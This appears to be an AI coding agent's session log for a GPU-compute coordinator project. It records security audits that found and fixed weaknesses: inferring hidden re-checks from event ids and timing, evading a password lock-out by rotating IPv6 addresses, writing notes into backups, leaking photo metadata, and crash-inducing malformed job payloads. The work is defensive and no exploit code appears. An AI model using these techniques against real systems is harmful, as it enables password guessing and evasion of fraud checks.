1. **A timeout is a promise to both sides.** "You may take up to 300 s" (the job) and "I'll wait 60 s" (the lease) were two different promises that didn't fit together. When two limits describe the same wait, one should be derived from the other.
2. **Honest and dishonest can look the same in the logs.** A slow honest rig and a rig that skips checks both "let the lease run out". Before blaming a rig, make sure the rules gave it a fair chance.
3. **Refuse impossible work at the door.** A job that can't be finished before its deadline only wastes rigs' time later; saying no when it's created costs nothing.
4. **When in doubt, err towards the safe side.** If a job's settings can't be read, assuming the longest run is the safe guess: the worst case is waiting a bit longer for a crashed rig, not throwing away honest work.

## 2026-11-28 (UTC): A rig could tell whose work it was re-checking, from public pages (0.5.70)

**Why this, why now.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" just means it's waiting for your review). Every GPU item left needs the rig or one of your decisions, so this session did the nineteenth "code audit" pass. Re-checks only work if a rig can't tell them from normal work: a cheater who knows "this one is a re-check" answers it honestly and fakes the rest. The threat model said spotting one took **two** rigs comparing prompts. This pass asked: **what can one rig, alone, learn from pages anyone can read?**

**Found, shown really happening** (old code, an in-process coordinator; no model was run)
1. **Every event had a number that counts up across the whole ledger.** The public job page (`GET /v1/jobs/{id}`, no login) listed each event with its `id`: 7, 8, 9, 10, … for everything that happens anywhere.
2. **A re-check's number was the original's plus one.** A re-check is made in the same step that accepts the work it re-checks, so "result accepted" for the original was, say, number 18, and "job created" for the re-check was always 19.
3. **So the rig doing a re-check could find whose work it was.** It opens its own job page (19), pages through the public ledger, opens each listed job, and finds the one whose "result accepted" is 18. This worked even with **six results accepted in the same second**, where the time alone can't decide.
4. **And the rig being re-checked could count its own re-checks.** Same trick the other way round: "is there a job created right after my result was accepted?" That's its trust tier, which is meant to stay private.
5. **Gaps gave away hidden events.** Private events (an auditor being picked, a hidden test aimed at a rig) were left off the page, but their numbers weren't skipped, so a missing number showed where one had been written.

**Shipped (`public-events-v1`)**
- **The public job page lists events without the number:** job, rig, event, detail, time. Same order as before (the database still sorts by the number internally, so two events in the same second never swap). The reply says `public_rules: ["public-events-v1"]`.
- **Your operator views keep the numbers**, so nothing is lost for you.
- Nothing else changed: same ledger layout, same signed job, same worker program.
- **Proof.**
  - The attack is written once as a test and run twice: on the operator's private data it finds the pair both ways (so it's a real attack, not a strawman), on the public pages it finds nothing.
  - Every kind of job (normal work, re-check, tie-breaker, hidden test, aimed hidden test) shows only the five listed fields, and no public reply (ledger, health, any job page) has an `id` anywhere.
  - A job that was rejected, handed out again and accepted, five events in one second, still shows them in the right order.
  - 8 new tests, **4 of them fail on the old code**. **2,447 tests in total: 2,446 passing, 1 skipped** on the committed tree (the one test that can't work as the all-powerful root user, as designed). Run on Python 3.13 and 3.11 (what CI uses).
  - I broke the new code 9 ways on purpose (ids back, an id under another name, ids in the column list, a field missing, private events shown, newest first, sort by time and name, rule not listed, sort by time only); **8 were caught**. The 9th, sorting by time only, gives exactly the same order today, because events in the same second stay in the order they were written and the ledger's clock never goes backwards (0.5.65), so it isn't a bug.
- **Honest limits (still open):** times are still shown to the second, and a re-check is still made in the same second its original is accepted. So a rig can look for "someone's result was accepted in the very second my job was made". With a few rigs each finishing one AI job a minute, an ordinary job shares its second with another rig's result about **3% of the time with 2 rigs, 8% with 5, 28% with 20**; a re-check does every time. That's a strong hint while the network is small, not proof. The fix is planned as its own slice (a short random wait before a re-check is released, signed when released); it needs a ledger format change, so it's in TASKS. Nothing to do on your side.

**What you learned**
1. **Numbers that count up tell strangers what happened next to what.** Ticket numbers, invoice numbers and database ids all leak order. If two things are made at the same moment, their numbers sit side by side.
2. **Hiding a thing means hiding its shape too.** We hid the words "audit scheduled", but the gap it left in the numbering was still there, like a blacked-out line in a document that still shows how long the line was.
3. **Test the attack, not just the fix.** Running the attacker's code on the full data first proves the attack is real; only then does "it finds nothing on the public pages" mean something.
4. **Fix the exact leak first, then measure the fuzzy one.** The numbers gave a certain answer at any traffic level; the timing gives a probability that shrinks as more rigs join. Both matter, but they need different fixes.

## 2026-11-28 (UTC): A re-check came out in the very second its original was accepted (0.5.71)

**Why this, why now.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" just means it's waiting for your review). Every GPU item left needs the rig or one of your decisions. The last session left one software-only item open on purpose: re-checks could still be spotted by their timing. This session closed it (the twentieth "code audit" pass).

**Found, shown really happening** (old code, an in-process coordinator; no model was run)
1. **Same second, every time.** A re-check is made in the same step that accepts the result it re-checks. So its public "job created" time was always exactly the second the original's "result accepted" was written, and both times are public. Ordinary jobs only line up with someone's result now and then.
2. **The deadline gave it away even without the job page.** A re-check gets the same time window as the original (300 s for a normal job), counted from that second. So "deadline minus 300" *was* the second the original was accepted, and the deadline is in the signed job every rig receives.
3. **It could be taken at once**, so the rig that got it knew it had been made moments earlier.

**Shipped (`recheck-release-v1`, ledger format 2)**
- **A new re-check is held out of sight.** It's stored with a release time and nothing else public: no "job created", its job page says "unknown job", it isn't in the public counts, no rig can take it, and it can't expire (its life hasn't started).
- **The wait is random:** a whole number of seconds between 60 and 600 (`RECHECK_DELAY_MIN_SECONDS` / `RECHECK_DELAY_MAX_SECONDS`), picked with the same secure randomness as audits.
- **A small timer releases it at its own second.** Once a second the coordinator looks for re-checks that are due. Releasing one starts its life there: its creation time, its public "job created", and a new deadline (release time + the same window), signed again. Then a random rig is picked to do it, as before. I first thought of releasing them when a rig next asks for work, and dropped it: the release would then share a second with that rig's lease or result, which is a new tell.
- **You can see it.** The operator health page shows how many re-checks are waiting, and warns if one is more than a minute past its release time (that means the timer isn't running).
- **Ledger format 2.** One new column and index. Code from before refuses a format-2 ledger (it would hand held re-checks out at once); upgrading is the usual one locked step.
- **Proof.**
  - 14 new tests, **all 14 fail on the old code**. The first shows the leak with the hold switched off; the others cover hiding, release time, signature, randomness, no expiry, the late warning, tie-breakers, ledger copies, the timer starting, surviving an error and stopping.
  - **A busy-network simulation** (5 rigs, 800 AI jobs over 4 simulated hours, every result re-checked). Hold off: 800 of 800 re-checks were in their original's second, and every re-check shared a second with someone's result, against 16% of ordinary jobs. Hold on: **0 of 800**, and re-checks and ordinary jobs shared a second with someone's result **equally often (14% each)**. A rig trying to guess whose work it got had a median of **72** accepted results to choose from.
  - I broke the new code 15 ways on purpose (re-check not hidden from claims, from assignment or from expiry, no re-signing, held flag ignored, public counts including it, creation time not moved, public page showing it, a fixed wait, the deadline counted from the wrong second, no timer, the timer dying on an error, tie-breakers not held, the late warning always on, releasing one second early). **All 15 were caught**, two of them only after I added a test for the ledger's own checks.
  - **2,461 tests in total: 2,460 passing, 1 skipped** on the committed tree (the one test that can't work as the all-powerful root user, as designed). Run on Python 3.13 and 3.11 (what CI uses).
- **Honest limits:** a result's check now finishes 1 to 10 minutes later. Prompts still repeat, so two rigs working together can still compare them. If you only ever queue work at fixed times, a job that appears in between is a hint. 60-600 s is a first guess; with very few results an hour, the window has few candidates in it. A "good to know" line is in USER_TODO; nothing to do now.

**What you learned**
1. **Timing is data.** Even with every label hidden, "made in the same second as X" tells people that two things are connected. Hiding a link means hiding *when*, not just *what*.
2. **Check every field that's derived from the leak.** The obvious leak was the creation time; the quiet one was the deadline, computed from the same second and signed into the job. When you fix a leak, look for anything calculated from it.
3. **The fix can't ride on someone else's action.** Releasing a re-check "when a rig next asks" would tie it to that rig's request, swapping one tell for another. A separate timer makes the release time belong to nobody.
4. **Compare against the normal case, not against zero.** The goal wasn't "re-checks never share a second with anything" (ordinary jobs do, 14% of the time). It was "re-checks look exactly like ordinary jobs", and the simulation measured exactly that.

## 2026-11-28 (UTC): One home network could get thousands of password guesses (0.5.72)

**Why this, why now.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" just means it's waiting for your review), and `main` has nothing the drafts branch is missing. Every GPU item left needs the rig or one of your decisions, so this session did the twenty-first "code audit" pass. The coordinator locks out anyone who sends 10 wrong passwords (operator token, submitter token, rig keys) in 10 minutes, and limits how fast anyone can send requests. Both count "per address". This pass asked: **what does someone with lots of addresses get?**

**Found, shown really happening** (old code; a real coordinator behind a stand-in proxy; no model was run)
1. **One IPv6 home connection comes with billions of addresses.** With IPv6, an internet provider gives each home or server a whole block (a "/64": about 18 billion billion addresses), and a computer can use a different one for every request. That's normal, not a hack.
2. **The lock-out counted each address separately.** So I sent 300 wrong operator tokens, each from a new address in one block: **all 300 were checked**, none refused. From a single address the same 300 gave 10 checked, 290 refused. The request limit could be dodged the same way.
3. **And the list of visitors got slow.** The coordinator only started forgetting visitors after 10,000 of them, and then every new one made it read the whole list while every other request waited: 0.3 ms each at 10,000 known, 3.5 ms at 100,000. Memory grew with no ceiling.

**Shipped (`client-prefix-v1`)**
- **One IPv6 network counts as one visitor.** Addresses in the same /64 share one request limit and one set of 10 guesses (`IPV6_CLIENT_PREFIX`, default 64; 128 = the old way). IPv4 is unchanged: one address, one visitor. The operator health page names the whole block (`2001:db8:1:2::/64`), which is exactly what you'd paste into a firewall rule, and the log still never shows an address.
- **A visitor list that stays small and fast.** Each new visitor looks at the two oldest entries and forgets any that is exactly like a brand-new one (limit refilled, no recent wrong password, nothing in progress). Forgetting those changes no answer, and it costs the same tiny amount (about 0.01 ms) whether 10,000 or 100,000 are known.
- **A hard ceiling.** At most 50,000 visitors are kept (`RATE_LIMIT_MAX_CLIENTS`). If the list is full of ones that just sent wrong passwords, new visitors share one "overflow" slot with its own limit. That's the safe way to fail: newcomers are slowed down, nobody gets extra guesses, and the health page warns.
- **Proof.**
  - The same real-server run after the fix: **10 checked, 290 refused.**
  - 18 new tests, **17 of them fail on the old code** (the 18th checks a used-up limit is never forgotten, which the old code also got right): the attack through a proxy and on a direct IPv6 connection, the shared request limit, the neighbouring network not affected, the old behaviour still available, one log tag per network, 30,000 new visitors in about 0.2 s (old code: 12.6 s), wrong passwords never forgotten early, and the overflow slot (also with 40 requests at once).
  - I broke the new code 17 ways on purpose; **16 were caught**. The 17th (moving a visitor to the back of the list when it comes back) only changes which entries get looked at first, never what is counted, so it isn't a bug.
  - **2,479 tests in total: 2,478 passing, 1 skipped** on the committed tree (the one test that can't work as the all-powerful root user, as designed). Run on Python 3.13 and 3.11 (what CI uses).
- **Honest limits:** two of your rigs on one IPv6 home network now share limits, like rigs behind one router already did. Someone with many networks (a provider may hand out 256 or even 65,536 blocks) still gets 10 guesses per block, so the real protection is a long random operator token; a "good to know" line is in USER_TODO. Over real HTTP at 20,000 new addresses the slow list only cost about 10% (the web server itself is the bigger cost at that size); the 3.5 ms figure is the coordinator's own time at 100,000. This container has no IPv6, so the direct-connection case is tested in-process, and the real-server run used the proxy path.

**What you learned**
1. **"Per address" means something different on IPv6.** On IPv4 an address is roughly one home. On IPv6 one home has billions, so anything that counts per address (limits, bans, "one vote each") has to count per network block instead.
2. **Fail closed when memory runs out.** When the visitor list is full, the choice is "forget someone" (which could hand a guesser fresh tries) or "make newcomers share" (which slows strangers down). For a password lock-out, slowing strangers is the safe choice.
3. **Only forget what makes no difference.** The new list doesn't forget "old" visitors, it forgets visitors that look exactly like new ones. That way cleaning up can never be used as a trick to reset a lock-out.
4. **Measure the cost of the cleanup itself.** The old code did clean up, but the cleanup read the whole list each time, so it got slower exactly when it was under attack.

## 2026-11-28 (UTC): Tools wrote their notes into a backup instead of the live ledger (0.5.73)

**Why this, why now.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" just means it's waiting for your review), and `main` has nothing the drafts branch is missing. Every GPU item left needs the rig or one of your decisions, so this session did the twenty-second "code audit" pass. The threat model had one small open line under #11: "a copy made from a backup isn't recorded". This pass asked the wider question: **what happens when any tool is pointed at a backup instead of the live ledger?**

**Why it matters.** Some tools leave a note in the ledger, and the coordinator relies on those notes later. "A copy of this period was shared" means the coordinator must never reuse that period's hidden tests (the rigs remember them). "This period was signed" means nothing may be filed into it afterwards. A revocation means that rig is out. If the note lands in a backup, the coordinator never sees it.

**Found, shown really happening** (old code, an in-process coordinator and the real command-line tools; no model was run)
1. **A shared copy made from a backup left its hidden tests usable.** The copy was made, its note went into the backup, and the live coordinator accepted the very same hidden test again (`200` instead of `409`). A rig that ran it would recognise it.
2. **Signing a report from a backup "worked"** and recorded the signature in the backup only.
3. **Revoking a rig, making an enrollment code or pausing on a backup "worked"** and changed nothing that mattered.
4. **A backup copied over the ledger by hand started without a word**, and a rig revoked after the backup logged in again. The restore tool from 0.5.67 carries revocations forward, but nothing stopped someone from skipping it with `cp`.
5. **Even just reading a backup changed it.** An unsigned report opened it for writing, switched its journal mode and left side files, so its fingerprint (sha256) changed.

**Shipped (`ledger-role-v1`)**
- **A backup now says it's a backup, inside the file.** SQLite has a 4-byte "which program is this file for" field in its header. `backup make` sets it to "backup", and a restore sets it to "replaced" on the old ledger it moves aside. The live ledger stays 0, so every existing ledger is unaffected. No table changes.
- **Writing refuses anything but the live ledger.** The coordinator and every tool that leaves a note (`ledger_copy export`, `rewards report --sign`, `workers`, `incident pause/resume`) check that field before touching the file, and stop with one line saying what the file is and what to do. It's checked twice: once as raw bytes before any lock or side file is made, and once through SQLite before anything is switched.
- **Reading still works, and now changes nothing.** An unsigned report, `review`, `vouches`, `incident status` and `backup check` all work on a backup, and the backup's fingerprint stays the same. `backup check` now shows `"ledger_role": "backup"`.
- **`backup restore` is the way back.** It clears the mark on the ledger it puts in place (so the coordinator starts), and marks the one it moves aside. Going back to that old one is also a restore.
- **Proof.**
  - 17 new tests, **15 of them fail on the old code** (the other 2 check edge cases of reading the field, and that shared copies stay unmarked). They replay all five problems above, check every refusal leaves the backup byte-for-byte unchanged with no side files, check an unsigned report on a backup gives exactly the same numbers as the live ledger, and cover marks after a backup, a restore, a restore onto an empty disk, an old unmarked backup, and going back to a replaced ledger.
  - One older test, which showed the hand-copy hole on purpose, now shows the refusal (and the hole only when the mark is wiped).
  - Also run as real programs: each tool printed its one-line refusal and exited with 2, and the real web server refused to start on a hand-copied backup.
  - I broke the new code 16 ways on purpose (each check removed, the wrong mark set, the restore not clearing or not setting marks, the wrong header position, only some roles refused, ...); **all 16 were caught.**
  - **2,496 tests in total: 2,495 passing, 1 skipped** on the committed tree (the one test that can't work as the all-powerful root user, as designed). Run on Python 3.13 and 3.11 (what CI uses).
- **Honest limits:** only files made by these tools are marked. A backup made with `cp`, any backup made before today, and a hand copy of the live ledger all look live. The mark tells you what a file *is*; it can't tell two live ledgers on two computers apart. When the coordinator refuses to start, the message is at the bottom of a Python error printout (the same as the "ledger too new" refusal). A "good to know" line is in USER_TODO; nothing to do now.

**What you learned**
1. **A note is only useful if it lands where it's read.** Several safety rules here are "write it down, check it later". If the writing goes to the wrong file, the rule quietly stops working, with no error anywhere.
2. **Make the file say what it is.** Instead of trusting people to point tools at the right file, the backup carries its own label, the way a photocopy might be stamped "COPY". Tools read the label, not the file name.
3. **Reading should never change what you read.** A backup is evidence. Opening it "just to look" must leave it byte-for-byte the same, or you can't prove later it wasn't touched.
4. **Close the shortcut, not just the official path.** The restore tool was already careful, but `cp` skipped all of it. The fix makes the shortcut fail loudly and points to the careful way.

## 2026-11-28 (UTC): Five new pages: Mine, Tokenomics, Litepaper, Casino, Meme Lab (0.5.74)

**Asked by you, live.** You picked: fresh Mine and Tokenomics drafts (your own drafts weren't in the repo, its history, your Drive or your artifacts), info-only casino page, all three Meme Lab parts, and a long technical litepaper.

**Shipped**
- `/mine`, `/tokenomics` (proposed numbers, each labelled; emission chart and table: 50% by year 3.5, 75% by year 7, cap 99,406,440), `/litepaper` (17 sections, every claim labelled built/tested/planned/undecided), `/casino` (not open, no sign-up, what must happen first, house rules, where to find help), `/meme-lab` (meme maker that runs in the browser with PNG download, brand kit, a reviewed submission form, gallery), `/meme-thanks`.
- New pages linked from every subpage footer; the homepage is unchanged.
- Fixed a display bug on all subpages: the big hero rings were painted over the header and the first section, dimming text.
- Hype guard: the "100x" check no longer flags the CPU name "Ryzen 5 5600X".
- **Proof:** site check and accessibility check pass on all pages; no sideways scroll at 390, 768 and 1440 px; no browser errors; the meme maker draws and exports; 2,503 tests (2,502 passing, 1 skipped).

**What you learned**
1. **A form for a gambling waitlist is itself a legal question**, so the casino page only informs.
2. **Labels beat promises.** Marking each number "proposed" or "leaning" lets the page exist before the decision.
3. **Layers matter in CSS.** A decoration placed "behind" can still paint over later content if it creates its own layer.

## 2026-11-28 (UTC): Hidden photo data in Meme Lab pictures (0.5.75)

**Why this, this hour.** CI was green on the drafts PR and every GPU-worker phase that doesn't need your rig or a decision from you is done, so I took the next "code audit" pass on the newest thing that takes files from strangers: the Meme Lab form from 0.5.74.

**Found (on the old tree).** The posting steps were "save the picture into `assets/memes/` and list it". I made a phone-style photo carrying where it was taken (GPS), the phone's make and model, the date, an editing note with a `C:\Users\<real name>` path, a comment, and 5 KB of "motion photo" video stuck after the end of the picture. Saved and listed like that, it passed every CI check (site check, accessibility check, page tests: all green). Merged, it would have put the sender's home location on the website and in GitHub's history for good. A stray file that wasn't listed (a `.DS_Store`) would also have gone public.

**Shipped**
- `python -m app.meme_gallery add <file> --name boat-sunset --alt "..." --credit "..."`: keeps only what's needed to draw the picture (pixels, colours, animation), drops everything else, names the file by what it really is (a PNG called `.jpg` becomes `.png`), and adds the line to `gallery.json`. It never overwrites and won't add to a gallery that's already broken.
- `python -m app.meme_gallery check`, a new CI step: fails if any picture in the folder still has hidden data, isn't listed, is a link, is listed twice, or if a list entry has odd fields, invisible characters or text the page would cut.
- `python -m app.meme_gallery inspect <file>` shows what a picture carries without changing it.
- Damaged files, files that aren't pictures, and pictures too big to show safely (over 8192 px a side, 40 megapixels or 8 MB) are refused. No image library is used: the tool walks the file's labelled parts and never decodes a stranger's pixels.
- `/meme-lab` now says hidden details are removed before posting (true now, and CI enforces it). Your to-do line and the note inside `gallery.json` now point to the tool.

**Proof**
- 78 new tests (`tests/test_meme_gallery.py`), including 3,000 seeded damaged copies; the real-tree test passes.
- 15 real pictures made with Pillow, ffmpeg and ImageMagick (GPS photos, CMYK, greyscale, progressive JPEG, colour profiles, animated PNG/WebP/GIF, a motion-photo tail): after cleaning, every frame is pixel-for-pixel the same, nothing hidden is left, and all 15 open in Chromium and ImageMagick at the right size.
- 30,000 random damaged files: no crash, worst 4 ms; cleaning a cleaned file never changes it. A worst-case 8 MB file takes about 0.5 s.
- I broke the new code 18 ways on purpose; all 18 were caught. An existing guard test also caught that I'd ended two name patterns with `$` (which lets a name end in a hidden line break); fixed to `\Z`.
- **2,581 tests in total: 2,580 passing, 1 skipped** on the committed tree (the root-only test, as designed); the new tests also pass on Python 3.11 (what CI uses).
- `/meme-lab` at 390, 768 and 1440 px: no sideways scroll, no browser errors; strict HTML parse, site check and accessibility check pass.

**Honest limits:** the tool can't see what's *in* a picture (a face, a street sign, a username in a screenshot), so your look still matters. It can't clean anything already in git history (nothing is there yet). A photo the camera marked as "turned" will show turned once that note is removed; the tool warns you. CI checks pull requests; it can't stop a push made straight to `main`.

**What you learned**
1. **A photo is a picture plus a hidden note.** Phones write where and when it was taken, and which phone, into the file itself. You can't see it, but anyone who downloads the file can read it.
2. **"Ignored" data is still data.** Browsers stop reading a JPEG at its end marker, so whatever is glued on after it (a video, a zip) is invisible on the page but fully there in the download.
3. **Keep a list of what's allowed, not of what's bad.** The tool keeps the few parts needed to draw a picture and drops everything else, so new kinds of hidden data are dropped too without anyone having to know about them.

## 2026-11-28 (UTC): The Meme Lab form now checks a picture before sending it (0.5.76)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it's waiting for your review), and `main` has nothing the drafts branch is missing. Every GPU item left needs the rig or a decision from you, so this session did the twenty-fourth "code audit" pass, on the other half of last hour's work: what the Meme Lab submission form actually sends.

**Found (old tree, real Chromium, the form's post caught before it left the browser)**
1. **A 9 MB picture was sent anyway.** The page said "up to 8 MB", but nothing checked. Netlify refuses a form post over 8 MB, so the visitor would get an error page and lose the description and credit they typed.
2. **A PDF was sent too.** The file picker's "pictures only" list is just a hint; anyone can switch it to "All files". A PDF renamed `.png` also went through.
3. **"Send it in" could attach a broken file.** When the browser can't make the picture, it hands back nothing, and the old code turned that "nothing" into a 4-byte file containing the word `null`, then said "Added to the submission form below."
4. **A picture the browser refuses to export** (a "tainted" canvas) threw an error nobody saw and left the visitor with no message.

**Shipped**
- The form checks the chosen file when it's picked, right after "Send it in", and again when Send is pressed (if the check is still running, Send waits for it): **under 7.5 MB** (room for the text fields under Netlify's 8 MB) and the **first bytes really are a PNG, JPEG, GIF or WebP**. Anything else blocks sending with the browser's own form message, and a new status line under the field says what's wrong (screen readers read it out).
- A picture the browser can't make is never attached; the visitor gets "Your browser could not make the picture." instead, for Download and Send it in alike.
- The page now says "under 7.5 MB … The form checks this before anything is sent."
- This is a convenience, not the gate: your review and `python -m app.meme_gallery add` still check every file before it's posted.

**Proof**
- 14 runs in real Chromium after the fix: the 9 MB file, the PDF, the renamed PDF, the empty file and a too-big file sent the instant it was picked were all stopped (nothing posted); a real JPEG, GIF, WebP and PNG, a normal "Send it in", and swapping a too-big file for a small one were posted; the failed and refused pictures gave the message and attached nothing; no browser errors. The worst case the maker can produce (a random-noise photo in the tall format) is 4.6 MB, well under the limit.
- 7 new tests (`tests/test_meme_form.py`), **6 fail on the old code**. One runs the page's own picture check under Node against 14 sample files.
- I broke the new code 12 ways on purpose; **11 were caught**. The 12th removed a length check that the next check already covers, so nothing changed.
- `/meme-lab` at 390, 768 and 1440 px: no sideways scroll, no browser errors; strict HTML parse, site check and accessibility check pass.
- **2,588 tests in total: 2,587 passing, 1 skipped** (the root-only test, as designed).

**Honest limits:** browsers without `requestSubmit` (Safari before 16) still get the check when the file is picked, just not the "wait for it" on Send. The page can't know Netlify's exact limit (8,000,000 or 8,388,608 bytes), so it stays under both. Nothing was sent to the real Netlify form from here.

**What you learned**
1. **A file picker's filter is a suggestion.** `accept="image/png,…"` only sets what the picker shows first. The page has to look at the file itself, and the server side (your review and the gallery tool) has to look again.
2. **Check the file's first bytes, not its name.** Every picture format starts with a fixed "signature" (PNG files start with `‰PNG`, JPEGs with `FF D8 FF`). A renamed PDF keeps its `%PDF` start, so it's caught.
3. **"Nothing" can turn into something.** Wrapping a missing value in a file made the text `null`, a real file that looked fine to the form. Check for "nothing" before using a value.
4. **Fail before the upload, not after.** Stopping a too-big file in the browser saves the visitor's typing and a wasted 9 MB upload.

## 2026-11-28 (UTC): Names and device IDs kept out of the tester form (0.5.77)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it's waiting for your review), and `main` has nothing the drafts branch is missing. Every GPU item left needs the rig or a decision from you, so this session did the twenty-fifth "code audit" pass, on the other form strangers fill in: the GPU tester sign-up on `/contribute`, and the command it tells them to run.

**Found (old tree)**
1. **The project probe printed device IDs and home folders.** Step 2 on `/contribute` says to run `python3 -m app.gpu_probe_cli` and paste the output. It ran `vulkaninfo --summary` with the volunteer's whole environment and printed everything. In a real run here (Mesa's software Vulkan driver, plus a screen-capture layer installed in the home folder, which is common on gaming PCs) it printed both device UUIDs and `ERROR: ... /home/alice/obs-vkcapture/libVkLayer_obs.so`.
2. **The form sent terminal prompts as typed.** In real Chromium, a paste with `alice@rig-01:~$` prompts, a `/home/alice/...` path and a `deviceUUID` was posted exactly like that. The page only asked people to remove names themselves.
3. **The inventory tool missed one case.** `app.hw_inventory` already removed the host and user name, but only the exact login name, so a home folder named differently, or a run with `sudo` (login name `root`), would have kept it.

**Shipped**
- `gpu_probe_cli` now runs `vulkaninfo` the same safe way the inventory tool does (fixed command, no shell, a bare environment so home-folder add-ons aren't loaded) and replaces the host name, user names (including the person who ran `sudo`), home-folder names and UUIDs with `[host]`, `[user]` and `[uuid]`. Its output says so.
- The inventory tool also replaces home-folder names (`/home/…`, `/Users/…`, `/var/home/…`, `C:\Users\…`).
- The tester form checks the "Hardware check output" box as you type, after "Attach", when the page loads and on Send. It looks for `user@host` names (prompts and email addresses), home folders, Windows user folders, UUIDs and network card (MAC) addresses, plus the 12,000-character limit (text added by a button skips the browser's own limit). A spoken status line says what it found; a **Remove them** button swaps each one for a placeholder; Send is blocked until they're gone.
- Step 2's wording now says the probe and the form do this.

**Proof**
- 15 new tests (`tests/test_gpu_probe.py`, `tests/test_contribute_form.py`); **all 15 fail on the old code**. The form tests run the page's own matching code under Node on real `vulkaninfo` and `lspci` text, check that ordinary output (the browser report, PCI addresses, version numbers) is left alone, and that cleaning twice changes nothing.
- I broke the new code 14 ways on purpose; **all 14 were caught**.
- Real Chromium at 390 and 1440 px: the old page posted the names; the new page blocked the first Send, cleaned with one click and posted only placeholders. The browser check's own report still sends first time. No sideways scroll at 390, 768 or 1440 px; strict HTML parse, site check and accessibility check pass.
- **2,603 tests: 2,602 passing, 1 skipped** on the committed tree (the root-only test, as designed). New tests also pass on Python 3.11.

**Honest limits:** the form can't spot a host name typed without a prompt, a real name written as plain text, or a serial number in a format it doesn't know. It's a helper, not a guarantee; you still read each sign-up. Nothing was sent to the real Netlify form.

**What you learned**
1. **A terminal prompt is a name tag.** `alice@rig-01:~$` is "user alice on the computer called rig-01". Copying a terminal window copies that too.
2. **Error messages leak paths.** Programs complain about files by their full path, and a full path on Linux or Mac usually starts with `/home/<your name>`.
3. **Run helper commands with a bare environment.** Starting `vulkaninfo` with only `PATH` set means it can't load add-ons from your home folder, so there's less to leak and less that can go wrong.
4. **Write patterns that every browser can read.** One newer regular-expression feature ("look-behind") makes Safari before 16.4 reject the whole script, which would also break the device check on the same page, so the form avoids it (and a test keeps it that way).

## 2026-11-28 (UTC): AI jobs no worker can run are refused before they're signed (0.5.78)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it's waiting for your review), and `main` has nothing the drafts branch is missing. Every GPU item left needs the rig or a decision from you, so this session did the twenty-sixth "code audit" pass, on the AI job format itself (`llm:generate`, Phase 2): can a job the coordinator accepted and signed still stop a worker? A worker trusts a signed job, so whatever the coordinator lets through reaches every rig.

**Found (old tree, in-process coordinator and the worker's own `run_job` with a fake llama-cli)**
1. **One job could stop rig after rig.** JSON lets you write a character as `\ud800`. That particular code is only half of a character pair; on its own Python reads it, but it can't be saved to a file. A prompt with one got `200` from `POST /v1/jobs` (and from `/v1/challenges`), was signed, and the worker crashed with `UnicodeEncodeError` while writing the prompt file. The lease runs out, the next rig takes the job and crashes too, until the job runs out of attempts.
2. **Typos were ignored without a word.** `"max_token": 200` (missing `s`) ran with the default 64 tokens; `"temperature": 0.8`, a setting this task doesn't have, did nothing. The job looked like it asked for more than it did.
3. **A key written twice was accepted.** `{"prompt": "a", "prompt": "b"}`: Python keeps the last copy, some other programs keep the first, so the job could mean two different questions depending on who reads it.
4. **The check could crash itself.** A payload nested 4,000 brackets deep, or a 5,000-digit number, raised a Python error other than the task's own "refused" error. The coordinator happened to catch it, but the worker runs the same check first, so a job like that would have stopped it too.

**Shipped**
- An AI job may only have `model_id`, `prompt`, `max_tokens`, `seed` and `timeout_s`, each once, and the prompt must be valid text. Anything else is refused with `422` and a short reason (key names cut to 40 plain characters, so a hostile key can't fill the logs or the screen).
- The check now only ever says "refused"; it never crashes. The AI runner also refuses an unwritable prompt itself, so a worker that gets such a job from an older coordinator prints "Could not run job ..." and keeps going.
- `challenge_pool add` refuses a hidden test the coordinator would refuse (including a payload or expected answer that isn't valid text), because `issue` crosses a test off before sending it and it would be used up for nothing.

**Proof**
- 42 new tests (`tests/test_llm_payload.py`); **29 fail on the old code** (the other 13 check that good jobs still pass and run). They pass on Python 3.13 and 3.11 (what CI uses).
- I broke the new code 12 ways on purpose; **all 12 were caught** (the first try missed one: a key name with accented letters slipped past the "plain characters" test, so I added that case).
- **2,645 tests in total: 2,644 passing, 1 skipped** on the committed tree (the root-only test, as designed). One timing test (`test_guess_slots`) failed once while I was installing Python 3.11 packages at the same moment; it passed three times on its own and in the clean full run.

**Honest limits:** jobs already queued with an extra key would now be refused by updated workers (there's no real ledger yet, so nothing is lost). Control characters and NUL in a prompt are still allowed on purpose (llama-cli reads the prompt from a file, and your screen views already clean them). Nothing ran on a GPU.

**What you learned**
1. **A signature says who sent it, not that it's safe.** The worker runs anything the coordinator signs, so the coordinator's checks are the rigs' only protection against a bad job, even an honest mistake.
2. **"Valid JSON" isn't the same as "valid text".** JSON can describe half of a character pair; most files, databases and network messages can't hold one. Check text where it enters, not where it breaks.
3. **Refuse what you don't recognise.** Ignoring unknown settings feels friendly, but it turns a typo into a job that quietly does something else. A clear "unknown key `max_token`" costs you ten seconds; a silent default costs a wrong result.
4. **A checker must never crash.** If the code that decides "is this OK?" can throw a surprise error, that error becomes the new way in. Every failure should come out as a plain "no, because ...".

## 2026-11-28 (UTC): One person typed two ways is one owner (0.5.79)

**Why this, this hour.** PR #5 has green CI and no merge conflicts (GitHub's "blocked" means it's waiting for your review), and `main` has nothing the drafts branch is missing. Every GPU item left needs the rig or a decision from you, so this session did the twenty-seventh "code audit" pass, on the rule that keeps one person from checking their own work: **rigs with the same owner never re-check or break ties on each other's results.** That rule rests on the owner label you type each time you make an enrollment code.

**Found (old tree, in-process coordinator)**
1. **`Alice` and `alice` were two different people.** Codes made for each gave two rigs the coordinator treated as strangers. With re-checks on, the second rig was handed the hidden re-run of the first rig's AI answer (`200`), and its matching answer marked the result `confirmed`. The consistency check found nothing wrong.
2. **`bob-smith`, `bob_smith` and `bob.smith` were three owners**, same problem.
3. **A published ledger copy told outsiders the same story**: `Alice` and `alice` became `owner-1` and `owner-2`.
4. **A new rig could pick a name that reads as an existing one**: `WK-A`, `wk_a` or `wka` next to `wk-a`, on your screens, the review queue and reports.
5. Found while fixing 3: the copy swapped in labels with one database update per owner, so a real owner literally called `owner-1` was merged with whoever got the label `owner-1` first.

**Shipped**
- Owner labels are saved in lower case (the reply and the CLI show the saved label).
